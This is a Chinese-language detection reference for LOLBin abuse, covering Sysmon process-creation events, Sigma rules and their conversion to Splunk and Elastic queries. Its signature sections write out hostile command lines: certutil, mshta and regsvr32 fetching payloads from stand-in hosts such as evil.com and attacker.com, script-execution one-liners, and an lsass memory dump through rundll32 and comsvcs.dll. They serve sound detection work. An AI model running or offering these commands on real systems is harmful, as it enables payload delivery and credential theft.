# LOLBAS 检测 API 参考

## Sysmon 事件 ID 1 — 进程创建（Process Creation）

Sysmon 为每个新进程捕获完整的命令行参数：

```xml
<EventID>1</EventID>
<Data Name="Image">C:\Windows\System32\certutil.exe</Data>
<Data Name="CommandLine">certutil -urlcache -split -f http://evil.com/payload.exe C:\Temp\p.exe</Data>
<Data Name="ParentImage">C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE</Data>
<Data Name="User">DOMAIN\jsmith</Data>
```

## 关键 LOLBin 特征签名

### certutil.exe（T1140, T1105）
```
certutil -urlcache -split -f http://malicious.com/file.exe output.exe
certutil -decode encoded.txt decoded.exe
certutil -encode payload.exe encoded.txt
```

### mshta.exe（T1218.005）
```
mshta http://attacker.com/malicious.hta
mshta vbscript:Execute("CreateObject(""Wscript.Shell"").Run ""cmd"":close")
```

### regsvr32.exe（T1218.010）
```
regsvr32 /s /n /u /i:http://attacker.com/file.sct scrobj.dll
```

### rundll32.exe（T1218.011）
```
rundll32.exe comsvcs.dll,MiniDump <lsass_pid> dump.bin full
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";eval("...");
```

## Sigma 规则格式

```yaml
title: Suspicious Certutil Download
id: e011f510-fae2-4e3a-b31c-5d6c8e9faccd
status: stable
logsource:
    category: process_creation
    product: windows
detection:
    selection:
        Image|endswith: '\certutil.exe'
    condition_args:
        CommandLine|contains|all:
            - '-urlcache'
            - '-f'
            - 'http'
    condition: selection and condition_args
level: high
tags:
    - attack.t1105
    - attack.t1140
```

## Sigma CLI 转换

```bash
# 将 Sigma 规则转换为 Splunk 查询
sigma convert -t splunk -p sysmon certutil_download.yml

# 转换为 Elastic 查询
sigma convert -t elasticsearch -p ecs_windows certutil_download.yml

# 验证 Sigma 规则语法
sigma check certutil_download.yml
```

## LOLBAS 项目 API

完整 LOLBin 数据库：https://lolbas-project.github.io/

```bash
# 克隆 LOLBAS 项目供离线参考
git clone https://github.com/LOLBAS-Project/LOLBAS.git
ls LOLBAS/yml/OSBinaries/   # 查看所有已记录的 LOLBin
```
